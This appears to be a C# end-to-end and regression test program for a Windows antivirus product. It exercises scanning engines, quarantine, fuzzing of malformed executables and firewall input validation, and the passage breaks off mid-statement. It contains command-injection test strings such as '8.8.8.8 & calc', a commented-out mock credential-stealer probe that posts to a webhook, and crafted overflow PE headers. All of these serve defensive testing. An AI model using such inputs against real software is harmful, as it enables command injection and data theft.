using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using SentinelGuard.Core.Engines.L0;
using SentinelGuard.Core.Engines.L1;
using SentinelGuard.Core.Engines.L2;
using SentinelGuard.Core.Engines.L3;
using SentinelGuard.Core.Models;
using SentinelGuard.Core.Services;

// Relaunch target of the update swap test: record the arguments and exit
if (Environment.GetEnvironmentVariable("SG_TEST_ARGS_FILE") is { Length: > 0 } argsFile)
{
    File.WriteAllText(argsFile, string.Join(' ', args));
    Environment.Exit(0);
}

Console.OutputEncoding = Encoding.UTF8;
Console.WriteLine("=== SentinelGuard End-to-End & Regression Verification ===");

var tempRoot = Path.Combine(Path.GetTempPath(), $"SG_Verify_{Guid.NewGuid():N}");
var appDataDir = Path.Combine(tempRoot, "appdata");
var samplesDir = Path.Combine(tempRoot, "samples");
Directory.CreateDirectory(samplesDir);

var rulesDir = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "..", "..", "..", "..", "rules"));
int passed = 0;
int failures = 0;

void AssertCheck(bool condition, string label, string detail = "")
{
    if (condition)
    {
        passed++;
        Console.WriteLine($"[PASS] {label}{(string.IsNullOrEmpty(detail) ? "" : $" — {detail}")}");
    }
    else
    {
        failures++;
        Console.WriteLine($"[FAIL] {label}{(string.IsNullOrEmpty(detail) ? "" : $" — {detail}")}");
    }
}

try
{
    using var orch = new ScanOrchestrator(rulesDir, appDataDir);

    // ==================== PART A: CORE E2E PIPELINE ====================

    // 1. Engine Discovery
    var health = await orch.GetHealthStatusAsync();
    AssertCheck(health.YaraXAvailable, "L1 YARA-X 自動偵測", $"{health.YaraXVersion} @ {health.YaraXPath}");
    AssertCheck(health.YaraRuleFileCount >= 2, "L1 YARA 規則載入", $"{health.YaraRuleFileCount} 份規則檔");
    AssertCheck(health.ClamAvAvailable, "L2 ClamAV 自動偵測", $"{health.ClamAvVersion} @ {health.ClamAvDirectory}");
    AssertCheck(health.SigmaRuleCount >= 5, "L3 Sigma 行為規則載入", $"{health.SigmaRuleCount} 條規則");

    // 2. L0 Authenticode & Cache on signed Windows notepad.exe
    var notepadPath = Path.Combine(Environment.SystemDirectory, "notepad.exe");
    if (File.Exists(notepadPath))
    {
        var r1 = await orch.ScanFileAsync(notepadPath);
        AssertCheck(r1.ThreatLevel == ThreatLevel.Clean && r1.IsSignatureValid && !string.IsNullOrWhiteSpace(r1.SignerName),
            "L0 系統檔案掃描與 Catalog 數位簽章驗證 (notepad.exe)",
            $"分數={r1.RiskScore}, 簽章有效={r1.IsSignatureValid}, 發行者={r1.SignerName}");

        var r2 = await orch.ScanFileAsync(notepadPath);
        AssertCheck(r2.FromCache, "L0 雜湊快取命中", $"第二次掃描耗時 {r2.ScanDurationMs}ms");
    }

    // 3. L1 Script Heuristics + YARA-X Detection on benign self-test script
    var testScript = EicarTestHelper.CreateBenignHeuristicTestScript(samplesDir);
    var scriptReport = await orch.ScanFileAsync(testScript, forceDeepScan: true);
    bool hasScriptHit = scriptReport.Evidences.Any(e => e.Engine == "SentinelScript");
    bool hasYaraHit = scriptReport.Evidences.Any(e => e.Engine == "YARA-X");
    AssertCheck(scriptReport.ThreatLevel >= ThreatLevel.High && hasScriptHit && hasYaraHit,
        "L1 啟發式 + YARA-X 雙重命中測試腳本",
        $"分數={scriptReport.RiskScore}, 等級={scriptReport.ThreatLevelDisplay}, 證據數={scriptReport.Evidences.Count}");

    // 3b. Batched Folder Scan (Pre-compiled YARA-X --scan-list + --cpu-limit + Media Fast-Skip)
    var dummyVideo = Path.Combine(samplesDir, "clip.mp4");
    File.WriteAllText(dummyVideo, "fake mp4 stream data");
    var folderReports = await orch.ScanFoldersAsync([samplesDir], forceDeepScan: false);
    var batchScriptRep = folderReports.FirstOrDefault(r => r.FilePath.Equals(testScript, StringComparison.OrdinalIgnoreCase));
    var batchMediaRep = folderReports.FirstOrDefault(r => r.FilePath.Equals(dummyVideo, StringComparison.OrdinalIgnoreCase));
    AssertCheck(batchScriptRep is not null && batchScriptRep.Evidences.Any(e => e.Engine == "YARA-X") && batchMediaRep?.ThreatLevel == ThreatLevel.Clean,
        "批次預編譯 YARA-X 掃描 + 媒體檔快速略過",
        $"資料夾共 {folderReports.Count} 檔, 測試腳本分數={batchScriptRep?.RiskScore}");

    // 4. Double extension masquerading test
    var fakeInvoice = Path.Combine(samplesDir, "invoice_2026.pdf.exe");
    File.WriteAllText(fakeInvoice, "benign dummy payload");
    var invReport = await orch.ScanFileAsync(fakeInvoice, forceDeepScan: true);
    AssertCheck(invReport.Evidences.Any(e => e.RuleName == "Double_Extension_Masquerading"),
        "L1 雙重副檔名偽裝偵測 (invoice_2026.pdf.exe)",
        $"分數={invReport.RiskScore}");

    // 5. AES-256 Quarantine & Integrity-Verified Restore
    var (qOk, qMsg, qRec) = orch.Quarantine.QuarantineFile(scriptReport);
    AssertCheck(qOk && qRec is not null && !File.Exists(testScript) && File.Exists(qRec.VaultFilePath),
        "AES-256 隔離保險庫加密與原檔清除", qMsg);

    if (qRec is not null)
    {
        var (rOk, rMsg) = orch.Quarantine.RestoreFile(qRec.Id);
        AssertCheck(rOk && File.Exists(testScript) && !File.Exists(qRec.VaultFilePath),
            "隔離檔案雜湊校驗與安全還原", rMsg);
    }

    // 6. L3 Sigma Behavioral EDR Detection
    var simAlerts = orch.BehaviorMonitor.TriggerSimulatedAlert();
    AssertCheck(simAlerts.Count >= 2,
        "L3 Sigma 行為規則引擎 (模擬 Office 啟動混淆 PowerShell)",
        $"命中 {simAlerts.Count} 條規則: {string.Join(", ", simAlerts.Select(a => a.RuleId))}");

    // 7. Real-time Folder Monitor detection + clean Stop
    var rtDetected = new TaskCompletionSource<FileScanReport>(TaskCreationOptions.RunContinuationsAsynchronously);
    orch.Settings.Current.MonitoredFolders = [samplesDir];
    orch.RealtimeMonitor.FileScanned += rep =>
    {
        if (rep.FileName.StartsWith("rt_probe_", StringComparison.OrdinalIgnoreCase))
            rtDetected.TrySetResult(rep);
    };
    orch.RealtimeMonitor.Start();
    var rtProbe = Path.Combine(samplesDir, "rt_probe_test.pdf.bat");
    File.WriteAllText(rtProbe, "rem harmless double ext probe");
    var completed = await Task.WhenAny(rtDetected.Task, Task.Delay(5000));
    AssertCheck(completed == rtDetected.Task && rtDetected.Task.Result.RiskScore >= 50,
        "即時資料夾監控自動攔截掃描",
        completed == rtDetected.Task ? $"分數={rtDetected.Task.Result.RiskScore}" : "逾時");
    // Trigger another file write right before Stop() to verify no crash on rapid stop
    File.WriteAllText(Path.Combine(samplesDir, "rt_stop_race.txt"), "race check");
    orch.RealtimeMonitor.Stop();

    // 8. Real-world Quick Scan benchmark on host PC
    var qsw = System.Diagnostics.Stopwatch.StartNew();
    var quickReports1 = await orch.RunQuickScanAsync();
    qsw.Stop();
    var firstMs = qsw.ElapsedMilliseconds;

    qsw.Restart();
    var quickReports2 = await orch.RunQuickScanAsync();
    qsw.Stop();
    var secondMs = qsw.ElapsedMilliseconds;
    AssertCheck(quickReports1.Count > 0 && firstMs < 30_000 && secondMs < 5_000,
        "商業級快速掃描實機速度基準",
        $"目標 {quickReports1.Count} 檔 | 首次 {firstMs}ms ({firstMs / 1000.0:F2}s) | 第二次快取 {secondMs}ms ({secondMs / 1000.0:F2}s)");

    // 9. L3 Real-Time Outbound Network Monitor + Offline C2 & LOLBin Detection + Firewall Guardrail
    var netSnap = orch.NetworkMonitor.CaptureOutboundSnapshot();
    var c2Eval = orch.NetworkMonitor.EvaluateConnectionRisk("unknown_app", "203.0.113.66", 443);
    var lolbinEval = orch.NetworkMonitor.EvaluateConnectionRisk("powershell", "1.1.1.1", 443);
    var portEval = orch.NetworkMonitor.EvaluateConnectionRisk("my_rat", "8.8.8.8", 4444);
    var browserPortEval = orch.NetworkMonitor.EvaluateConnectionRisk("chrome", "8.8.8.8", 4444);
    var cleanEval = orch.NetworkMonitor.EvaluateConnectionRisk("notepad", "1.1.1.1", 443);
    var svchostGuard = orch.NetworkMonitor.BlockProgramOutbound(Path.Combine(Environment.SystemDirectory, "svchost.exe"));
    AssertCheck(
        orch.NetworkMonitor.MaliciousIpCount >= 5 &&
        c2Eval.Level == ThreatLevel.Critical &&
        lolbinEval.Level == ThreatLevel.High &&
        portEval.Level == ThreatLevel.Medium &&
        browserPortEval.Level == ThreatLevel.Clean &&
        cleanEval.Level == ThreatLevel.Clean &&
        !svchostGuard.Success,
        "L3 即時對外連線監控 + 風險分級邊界 + 防火牆護欄",
        $"對外連線 {netSnap.Count} 條 | 惡意名單 {orch.NetworkMonitor.MaliciousIpCount} 筆");

    // 10. Personal Threat YARA-X Ruleset (Python Webhook Stealer)
    var pyStealerProbe = Path.Combine(samplesDir, "benign_stealer_probe.py");
    File.WriteAllText(pyStealerProbe, "# harmless test\n# import os\n# data = os.environ\n# url = 'https://discord.com/api/webhooks/000/test'\n");
    var pyReport = await orch.ScanFileAsync(pyStealerProbe, forceDeepScan: true);
    AssertCheck(
        health.YaraRuleFileCount >= 2 && pyReport.Evidences.Any(e => e.RuleName == "Suspicious_Python_Stealer_Or_Obfuscated_Exec"),
        "個人高危 YARA-X 規則庫 (模擬 Python 竊密腳本命中)",
        $"規則檔 {health.YaraRuleFileCount} 份 | 分數={pyReport.RiskScore}");

    // ==================== PART B: DESTRUCTIVE & BOUNDARY REGRESSION TESTS ====================
    Console.WriteLine();
    Console.WriteLine("--- Regression & Destructive Boundary Tests ---");

    // 11. Corrupted JSON resilience (SettingsService & ScanCacheService)
    var corruptSettingsDir = Path.Combine(tempRoot, "corrupt_settings");
    Directory.CreateDirectory(corruptSettingsDir);
    File.WriteAllText(Path.Combine(corruptSettingsDir, "settings.json"), "{ invalid json !!!");
    var recoveredSettings = new SettingsService(corruptSettingsDir);
    bool corruptRecovered = recoveredSettings.Current is not null &&
                            recoveredSettings.Current.MonitoredFolders is not null &&
                            recoveredSettings.Current.ExcludedPaths is not null;

    var nullFieldsDir = Path.Combine(tempRoot, "null_settings");
    Directory.CreateDirectory(nullFieldsDir);
    File.WriteAllText(Path.Combine(nullFieldsDir, "settings.json"),
        """{"MonitoredFolders":null,"ExcludedPaths":null,"MaxScanFileSizeMb":-10,"AutoUpdateIntervalHours":0,"AutoQuarantineThreshold":999,"ClamdPort":99999}""");
    var sanitizedSettings = new SettingsService(nullFieldsDir);
    bool sanitizedOk = sanitizedSettings.Current.MonitoredFolders is not null &&
                       sanitizedSettings.Current.ExcludedPaths is not null &&
                       sanitizedSettings.Current.MaxScanFileSizeMb >= 1 &&
                       sanitizedSettings.Current.AutoUpdateIntervalHours >= 4;
    AssertCheck(corruptRecovered && sanitizedOk,
        "回歸 #11a: SettingsService 損毀 JSON 回復與 null/越界欄位防禦",
        $"corrupt={corruptRecovered}, sanitized={sanitizedOk}, maxMb={sanitizedSettings.Current.MaxScanFileSizeMb}, interval={sanitizedSettings.Current.AutoUpdateIntervalHours}");

    var corruptCacheDir = Path.Combine(tempRoot, "corrupt_cache");
    Directory.CreateDirectory(corruptCacheDir);
    File.WriteAllText(Path.Combine(corruptCacheDir, "scan_cache.json"), "{ broken_cache");
    using (var c1 = new ScanCacheService(corruptCacheDir))
    {
        AssertCheck(c1.GetEntryCount() == 0, "回歸 #11b: ScanCacheService 損毀 JSON 安全重建");
    }

    var evilCacheDir = Path.Combine(tempRoot, "evil_cache");
    Directory.CreateDirectory(evilCacheDir);
    File.WriteAllText(Path.Combine(evilCacheDir, "scan_cache.json"),
        """{"C:\\null_entry.exe":null,"C:\\bad_ticks_neg.exe":{"FileSize":10,"LastWriteUtcTicks":100,"ThreatLevel":0,"CachedAtUtcTicks":-5},"C:\\bad_ticks_max.exe":{"FileSize":10,"LastWriteUtcTicks":100,"ThreatLevel":0,"CachedAtUtcTicks":9223372036854775807}}""");
    bool evilCacheSafe = true;
    try
    {
        using var c2 = new ScanCacheService(evilCacheDir);
        bool hit1 = c2.TryGetCachedCleanReport(@"C:\null_entry.exe", 10, 100, out _);
        bool hit2 = c2.TryGetCachedCleanReport(@"C:\bad_ticks_neg.exe", 10, 100, out _);
        bool hit3 = c2.TryGetCachedCleanReport(@"C:\bad_ticks_max.exe", 10, 100, out _);
        evilCacheSafe = !hit1 && !hit2 && !hit3;
    }
    catch (Exception ex)
    {
        evilCacheSafe = false;
        Console.WriteLine($"    Exception: {ex.GetType().Name}: {ex.Message}");
    }
    AssertCheck(evilCacheSafe, "回歸 #11c: ScanCacheService 抵禦 null entry 與越界 Ticks 不崩潰");

    // 12. Concurrent Stress Test (ScanCacheService & SettingsService)
    var stressDir = Path.Combine(tempRoot, "stress");
    bool cacheStressOk = true;
    try
    {
        using (var stressCache = new ScanCacheService(stressDir))
        {
            var tasks = Enumerable.Range(0, 16).Select(worker => Task.Run(() =>
            {
                for (int i = 0; i < 40; i++)
                {
                    var path = $@"C:\synthetic\w{worker}_f{i}.bin";
                    stressCache.UpsertCleanReport(new FileScanReport
                    {
                        FilePath = path,
                        FileSize = 1024 + i,
                        ThreatLevel = ThreatLevel.Clean
                    }, 638000000000000000L + i);
                    stressCache.TryGetCachedCleanReport(path, 1024 + i, 638000000000000000L + i, out _);
                    if (i % 10 == 0) stressCache.FlushIfDirty();
                }
            })).ToArray();
            await Task.WhenAll(tasks);
            stressCache.FlushIfDirty();
        }

        // Reload and verify valid JSON + persisted entries
        using var reloadedCache = new ScanCacheService(stressDir);
        cacheStressOk = reloadedCache.GetEntryCount() == 16 * 40 &&
                        reloadedCache.TryGetCachedCleanReport(@"C:\synthetic\w15_f39.bin", 1024 + 39, 638000000000000000L + 39, out var rep) &&
                        rep is not null;
    }
    catch (Exception ex)
    {
        cacheStressOk = false;
        Console.WriteLine($"    Cache stress error: {ex.Message}");
    }
    AssertCheck(cacheStressOk, "回歸 #12a: ScanCacheService 高併發寫入/讀取/原子落盤零遺失");

    bool settingsStressOk = true;
    try
    {
        var stressSettings = new SettingsService(stressDir);
        var sTasks = Enumerable.Range(0, 12).Select(i => Task.Run(() =>
        {
            for (int j = 0; j < 15; j++)
            {
                stressSettings.Save();
            }
        })).ToArray();
        await Task.WhenAll(sTasks);
        var reread = JsonSerializer.Deserialize<AppSettings>(File.ReadAllText(Path.Combine(stressDir, "settings.json")));
        settingsStressOk = reread is not null;
    }
    catch (Exception ex)
    {
        settingsStressOk = false;
        Console.WriteLine($"    Settings stress error: {ex.Message}");
    }
    AssertCheck(settingsStressOk, "回歸 #12b: SettingsService 併發 Save 原子寫入零 IOException");

    // 13. Quarantine Security: Tamper Detection, Orphan Cleanup, Restore Collision, Empty Hash, Path Escape
    var qTestDir = Path.Combine(tempRoot, "quarantine_tests");
    var qWorkDir = Path.Combine(qTestDir, "files");
    Directory.CreateDirectory(qWorkDir);
    var qSvc = new QuarantineService(Path.Combine(qTestDir, "appdata"));

    // 13a. Quarantine file with empty Sha256 in report -> should auto-compute SHA-256
    var noHashFile = Path.Combine(qWorkDir, "no_hash_sample.txt");
    File.WriteAllText(noHashFile, "sentinel quarantine integrity payload 12345");
    var (qNoHashOk, _, qNoHashRec) = qSvc.QuarantineFile(new FileScanReport { FilePath = noHashFile, Sha256 = "", FileSize = 41 });
    AssertCheck(qNoHashOk && qNoHashRec is not null && qNoHashRec.Sha256.Length == 64,
        "回歸 #13a: 隔離時若 report.Sha256 為空自動補算 SHA-256",
        $"shaLen={qNoHashRec?.Sha256.Length}");

    // 13b. Tampered .sgq blob -> Restore MUST fail AND MUST NOT leave corrupted file at OriginalPath
    if (qNoHashRec is not null)
    {
        var blobBytes = File.ReadAllBytes(qNoHashRec.VaultFilePath);
        blobBytes[^1] ^= 0xFF; // corrupt padding / last ciphertext byte
        File.WriteAllBytes(qNoHashRec.VaultFilePath, blobBytes);

        var (tamperOk, tamperMsg) = qSvc.RestoreFile(qNoHashRec.Id);
        AssertCheck(!tamperOk && !File.Exists(noHashFile),
            "回歸 #13b: 隔離檔遭竄改時拒絕還原且不在目標路徑殘留損毀檔",
            tamperMsg);
        qSvc.DeletePermanently(qNoHashRec.Id);
    }

    // 13c. Hash mismatch (valid ciphertext, wrong recorded hash) -> Restore MUST fail AND not overwrite existing file
    var hashMismatchFile = Path.Combine(qWorkDir, "hash_mismatch.txt");
    File.WriteAllText(hashMismatchFile, "original clean content");
    var (qmOk, _, qmRec) = qSvc.QuarantineFile(new FileScanReport { FilePath = hashMismatchFile, FileSize = 22 });
    if (qmOk && qmRec is not null)
    {
        // Tamper expected SHA-256 in vault_index.json
        var indexPath = Path.Combine(qSvc.VaultDirectory, "vault_index.json");
        var indexJson = File.ReadAllText(indexPath).Replace(qmRec.Sha256, new string('0', 64));
        File.WriteAllText(indexPath, indexJson);

        // Place an innocent existing file at the original path to verify it won't be overwritten on failed restore
        File.WriteAllText(hashMismatchFile, "precious_existing_file");
        var (hmOk, hmMsg) = qSvc.RestoreFile(qmRec.Id);
        bool preserved = File.Exists(hashMismatchFile) && File.ReadAllText(hashMismatchFile) == "precious_existing_file";
        AssertCheck(!hmOk && preserved,
            "回歸 #13c: 雜湊校驗不符時中止還原且不覆寫既有檔案",
            hmMsg);
        qSvc.DeletePermanently(qmRec.Id);
    }

    // 13d. Restore collision safety when a new file already occupies OriginalPath
    var collideFile = Path.Combine(qWorkDir, "collide.txt");
    File.WriteAllText(collideFile, "quarantined_v1");
    var (qcOk, _, qcRec) = qSvc.QuarantineFile(new FileScanReport { FilePath = collideFile, FileSize = 14 });
    if (qcOk && qcRec is not null)
    {
        File.WriteAllText(collideFile, "new_file_v2_must_survive");
        var (rcOk, rcMsg) = qSvc.RestoreFile(qcRec.Id);
        bool existingIntact = File.ReadAllText(collideFile) == "new_file_v2_must_survive";
        AssertCheck(rcOk && existingIntact,
            "回歸 #13d: 還原路徑已有新檔時自動避開覆寫並保留既有檔案",
            rcMsg);
    }

    // 13e. Locked file quarantine must NOT leave orphan .sgq blob in vault
    var lockedFile = Path.Combine(qWorkDir, "locked_sample.bin");
    File.WriteAllText(lockedFile, "locked payload");
    int sgqBefore = Directory.GetFiles(qSvc.VaultDirectory, "*.sgq").Length;
    bool lockedQResult;
    using (var lockStream = new FileStream(lockedFile, FileMode.Open, FileAccess.ReadWrite, FileShare.Read))
    {
        var (lOk, _, _) = qSvc.QuarantineFile(new FileScanReport { FilePath = lockedFile, FileSize = 14 });
        lockedQResult = lOk;
    }
    int sgqAfter = Directory.GetFiles(qSvc.VaultDirectory, "*.sgq").Length;
    AssertCheck(!lockedQResult && sgqAfter == sgqBefore,
        "回歸 #13e: 目標檔遭鎖定隔離失敗時不殘留孤兒 .sgq 檔",
        $"sgqBefore={sgqBefore}, sgqAfter={sgqAfter}");

    // 13f. Permanent delete & nonexistent record handling
    var delMissing = qSvc.DeletePermanently("nonexistent_id_12345");
    AssertCheck(!delMissing.Success, "回歸 #13f: 永久刪除不存在隔離 ID 安全回傳 false");

    // 13g. VaultFilePath traversal escape protection
    var outsideVictim = Path.Combine(qWorkDir, "outside_victim.txt");
    File.WriteAllText(outsideVictim, "must_not_be_deleted_by_vault");
    var escapeFile = Path.Combine(qWorkDir, "escape_seed.txt");
    File.WriteAllText(escapeFile, "seed");
    var (qeOk, _, qeRec) = qSvc.QuarantineFile(new FileScanReport { FilePath = escapeFile, FileSize = 4 });
    if (qeOk && qeRec is not null)
    {
        var idxPath = Path.Combine(qSvc.VaultDirectory, "vault_index.json");
        var escapedIdx = File.ReadAllText(idxPath).Replace(
            JsonSerializer.Serialize(qeRec.VaultFilePath),
            JsonSerializer.Serialize(outsideVictim));
        File.WriteAllText(idxPath, escapedIdx);
        var restoreEscape = qSvc.RestoreFile(qeRec.Id);
        var deleteEscape = qSvc.DeletePermanently(qeRec.Id);
        bool victimSurvived = File.Exists(outsideVictim) && File.ReadAllText(outsideVictim) == "must_not_be_deleted_by_vault";
        AssertCheck(!restoreEscape.Success && victimSurvived,
            "回歸 #13g: 隔離保險庫拒絕 VaultFilePath 路徑穿越還原且不刪除外部檔案",
            $"restoreBlocked={!restoreEscape.Success}, victimSurvived={victimSurvived}, indexCleaned={deleteEscape.Success}");
    }

    // 14. PE Heuristic Malformed Binary Fuzzing (Integer Overflow, Truncation, High Entropy, RTLO)
    var peAnalyzer = new PeHeuristicAnalyzer();
    var fuzzDir = Path.Combine(tempRoot, "pe_fuzz");
    Directory.CreateDirectory(fuzzDir);

    bool peFuzzNoCrash = true;
    try
    {
        // 14a: e_lfanew = int.MaxValue - 4 (overflows peOffset + 24)
        var peOverflow1 = new byte[128];
        peOverflow1[0] = 0x4D; peOverflow1[1] = 0x5A; // MZ
        BitConverter.GetBytes(int.MaxValue - 4).CopyTo(peOverflow1, 0x3C);
        var p1 = Path.Combine(fuzzDir, "overflow_lfanew.exe");
        File.WriteAllBytes(p1, peOverflow1);
        _ = peAnalyzer.Analyze(p1, isValidlySigned: false);

        // 14b: section rawPtr = 0xFFFFF000, rawSize = 0x2000 (uint wrap-around to 0x1000 <= data.Length)
        var peOverflow2 = new byte[8192];
        peOverflow2[0] = 0x4D; peOverflow2[1] = 0x5A; // MZ
        BitConverter.GetBytes(0x80).CopyTo(peOverflow2, 0x3C); // e_lfanew = 0x80
        peOverflow2[0x80] = 0x50; peOverflow2[0x81] = 0x45; // PE\0\0
        BitConverter.GetBytes((ushort)1).CopyTo(peOverflow2, 0x80 + 6); // numSections = 1
        BitConverter.GetBytes((ushort)0).CopyTo(peOverflow2, 0x80 + 20); // sizeOfOptionalHeader = 0
        int secOff = 0x80 + 24;
        Encoding.ASCII.GetBytes(".evil\0\0\0").CopyTo(peOverflow2, secOff);
        BitConverter.GetBytes(0x2000u).CopyTo(peOverflow2, secOff + 16); // rawSize = 8192 (> 4096)
        BitConverter.GetBytes(0xFFFFF000u).CopyTo(peOverflow2, secOff + 20); // rawPtr wraps around!
        var p2 = Path.Combine(fuzzDir, "overflow_section.exe");
        File.WriteAllBytes(p2, peOverflow2);
        _ = peAnalyzer.Analyze(p2, isValidlySigned: false);

        // 14c: numSections = 65535 + truncated PE
        var peTrunc = new byte[0xA0];
        peTrunc[0] = 0x4D; peTrunc[1] = 0x5A;
        BitConverter.GetBytes(0x40).CopyTo(peTrunc, 0x3C);
        peTrunc[0x40] = 0x50; peTrunc[0x41] = 0x45;
        BitConverter.GetBytes((ushort)65535).CopyTo(peTrunc, 0x40 + 6);
        BitConverter.GetBytes((ushort)0xFFF0).CopyTo(peTrunc, 0x40 + 20);
        var p3 = Path.Combine(fuzzDir, "truncated_pe.exe");
        File.WriteAllBytes(p3, peTrunc);
        _ = peAnalyzer.Analyze(p3, isValidlySigned: false);

        // 14d: zero-byte file
        var p4 = Path.Combine(fuzzDir, "empty.exe");
        File.WriteAllBytes(p4, []);
        _ = peAnalyzer.Analyze(p4, isValidlySigned: false);
    }
    catch (Exception ex)
    {
        peFuzzNoCrash = false;
        Console.WriteLine($"    PE fuzz crash: {ex.GetType().Name}: {ex.Message}");
    }
    AssertCheck(peFuzzNoCrash, "回歸 #14a: PeHeuristicAnalyzer 畸形 PE 整數溢位/截斷 Fuzzing 零崩潰");

    // 14e: High-entropy unsigned PE detection
    var highEntBytes = RandomNumberGenerator.GetBytes(64 * 1024);
    highEntBytes[0] = 0x4D; highEntBytes[1] = 0x5A;
    var pHighEnt = Path.Combine(fuzzDir, "packed_sim.exe");
    File.WriteAllBytes(pHighEnt, highEntBytes);
    var (entVal, entEv) = peAnalyzer.Analyze(pHighEnt, isValidlySigned: false);
    AssertCheck(entVal >= 7.8 && entEv.Any(e => e.RuleName == "High_Entropy_Packed_PE"),
        "回歸 #14b: 高熵值未簽署 PE 偵測",
        $"熵值={entVal:F2}");

    // 14f: Unicode RTLO (\u202E) masquerading & trailing-space double extension
    var rtloPath = Path.Combine(fuzzDir, "invoice_\u202Efdp.exe");
    File.WriteAllText(rtloPath, "benign rtlo filename probe");
    var (_, rtloEv) = peAnalyzer.Analyze(rtloPath, isValidlySigned: false);
    var spacedExtPath = Path.Combine(fuzzDir, "report.pdf   .exe");
    File.WriteAllText(spacedExtPath, "benign spaced double ext probe");
    var (_, spacedEv) = peAnalyzer.Analyze(spacedExtPath, isValidlySigned: false);
    AssertCheck(
        rtloEv.Any(e => e.RuleName == "Unicode_RTLO_Masquerading") &&
        spacedEv.Any(e => e.RuleName == "Double_Extension_Masquerading"),
        "回歸 #14c: Unicode RTLO 偽裝與含空白雙重副檔名偵測");

    // 15. Path Exclusion Boundary (no sibling prefix bypass) & Deep Scan of dev/cache folder
    var exclBase = Path.Combine(tempRoot, "SafeDir");
    var exclSibling = Path.Combine(tempRoot, "SafeDirEvil");
    Directory.CreateDirectory(exclBase);
    Directory.CreateDirectory(exclSibling);
    orch.Settings.Current.ExcludedPaths.Add(exclBase);
    bool insideExcluded = orch.IsExcluded(Path.Combine(exclBase, "ok.exe"));
    bool siblingNotExcluded = !orch.IsExcluded(Path.Combine(exclSibling, "evil.exe"));
    AssertCheck(insideExcluded && siblingNotExcluded,
        "回歸 #15a: IsExcluded 目錄邊界檢查（防止 SafeDir 誤排除 SafeDirEvil）",
        $"inside={insideExcluded}, siblingNotExcluded={siblingNotExcluded}");

    var deepCacheDir = Path.Combine(tempRoot, "deep_scan_target", "cache");
    Directory.CreateDirectory(deepCacheDir);
    var hiddenInCache = EicarTestHelper.CreateBenignHeuristicTestScript(deepCacheDir);
    var deepReports = await orch.ScanFoldersAsync([Path.Combine(tempRoot, "deep_scan_target")], forceDeepScan: true);
    bool caughtInCache = deepReports.Any(r => r.FilePath.Equals(hiddenInCache, StringComparison.OrdinalIgnoreCase) && r.ThreatLevel >= ThreatLevel.High);
    AssertCheck(caughtInCache,
        "回歸 #15b: 顯式資料夾深度掃描不誤略名為 cache 的子目錄",
        $"掃描 {deepReports.Count} 檔, 命中={caughtInCache}");

    // 16. Firewall Input Validation & System Process Guardrails (ZERO live firewall changes!)
    string[] rejectedIps =
    [
        "", "   ", "not-an-ip", "127.0.0.1", "10.0.0.1", "192.168.1.1",
        "172.16.0.1", "169.254.1.1", "100.64.0.1", "224.0.0.1", "255.255.255.255",
        "134744072", "8.8.8.8 & calc", "8.8.8.8\" dir=in", "::1"
    ];
    var failedIpRejects = rejectedIps.Where(ip => orch.NetworkMonitor.BlockRemoteIp(ip).Success).ToList();
    AssertCheck(failedIpRejects.Count == 0,
        "回歸 #16a: 防火牆 BlockRemoteIp 嚴格驗證（擋內網/CGNAT/整數IP/指令注入）",
        failedIpRejects.Count == 0 ? $"全部 {rejectedIps.Length} 組非法輸入皆攔截" : $"漏擋: {string.Join(", ", failedIpRejects)}");

    string[] rejectedRules =
    [
        "", "Windows Update", "SentinelGuard Block \" dir=out",
        "SentinelGuard Block test\r\ncalc", "SentinelGuard Block a & calc"
    ];
    var failedRuleRejects = rejectedRules.Where(r => orch.NetworkMonitor.UnblockFirewallRule(r).Success).ToList();
    var explorerGuard = orch.NetworkMonitor.BlockProgramOutbound(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "explorer.exe"));
    var missingExeGuard = orch.NetworkMonitor.BlockProgramOutbound(Path.Combine(tempRoot, "does_not_exist.exe"));
    AssertCheck(failedRuleRejects.Count == 0 && !explorerGuard.Success && !missingExeGuard.Success,
        "回歸 #16b: 防火牆 UnblockFirewallRule 注入防禦與系統行程/不存在檔案保護",
        failedRuleRejects.Count == 0 ? "全部非法規則名與系統程式皆攔截" : $"漏擋: {string.Join(", ", failedRuleRejects)}");

    bool procGuardsOk =
        !ProcessActionService.SuspendProcess(0).Success &&
        !ProcessActionService.SuspendProcess(4).Success &&
        !ProcessActionService.SuspendProcess(Environment.ProcessId).Success &&
        !ProcessActionService.TerminateProcess(Environment.ProcessId).Success &&
        !ProcessActionService.TerminateProcess(9999999).Success;
    AssertCheck(procGuardsOk, "回歸 #16c: ProcessActionService 系統核心/自身/不存在 PID 防呆護欄");

    // 17. Sigma Rule Engine Resilience (corrupt JSON, null lists, empty-condition rule, concurrent Reload+Evaluate)
    var sigmaTestFile = Path.Combine(tempRoot, "test_sigma.json");
    File.WriteAllText(sigmaTestFile, "{ bad sigma json");
    var sigmaBad = new SigmaRuleEngine(sigmaTestFile);
    bool sigmaCorruptOk = sigmaBad.Rules.Count == 0;

    File.WriteAllText(sigmaTestFile, """
    [
      {
        "Id": "EMPTY-RULE",
        "Name": "Empty Conditions Must Not Match Everything",
        "EventIds": [1],
        "ParentImageContainsAny": null,
        "ImageContainsAny": null,
        "CommandLineContainsAny": null,
        "CommandLineContainsAll": null,
        "TargetObjectContainsAny": null
      },
      {
        "Id": "VALID-RULE",
        "Name": "Specific Rule",
        "EventIds": [1],
        "ImageContainsAny": ["evil_probe.exe"]
      }
    ]
    """);
    var sigmaEdge = new SigmaRuleEngine(sigmaTestFile);
    var benignEv = new BehaviorEventData { EventId = 1, Image = @"C:\Windows\notepad.exe", CommandLine = "notepad.exe" };
    var hitEv = new BehaviorEventData { EventId = 1, Image = @"C:\Temp\evil_probe.exe", CommandLine = "evil_probe.exe" };
    var benignHits = sigmaEdge.Evaluate(benignEv);
    var probeHits = sigmaEdge.Evaluate(hitEv);

    bool sigmaConcurrentOk = true;
    try
    {
        var reloadTask = Task.Run(() => { for (int i = 0; i < 40; i++) sigmaEdge.ReloadRules(); });
        var evalTask = Task.Run(() => { for (int i = 0; i < 200; i++) _ = sigmaEdge.Evaluate(hitEv); });
        await Task.WhenAll(reloadTask, evalTask);
    }
    catch (Exception ex)
    {
        sigmaConcurrentOk = false;
        Console.WriteLine($"    Sigma concurrency error: {ex.Message}");
    }
    AssertCheck(sigmaCorruptOk && benignHits.Count == 0 && probeHits.Any(a => a.RuleId == "VALID-RULE") && sigmaConcurrentOk,
        "回歸 #17: SigmaRuleEngine 損毀 JSON / null 欄位 / 空條件防誤報 / 併發重載安全",
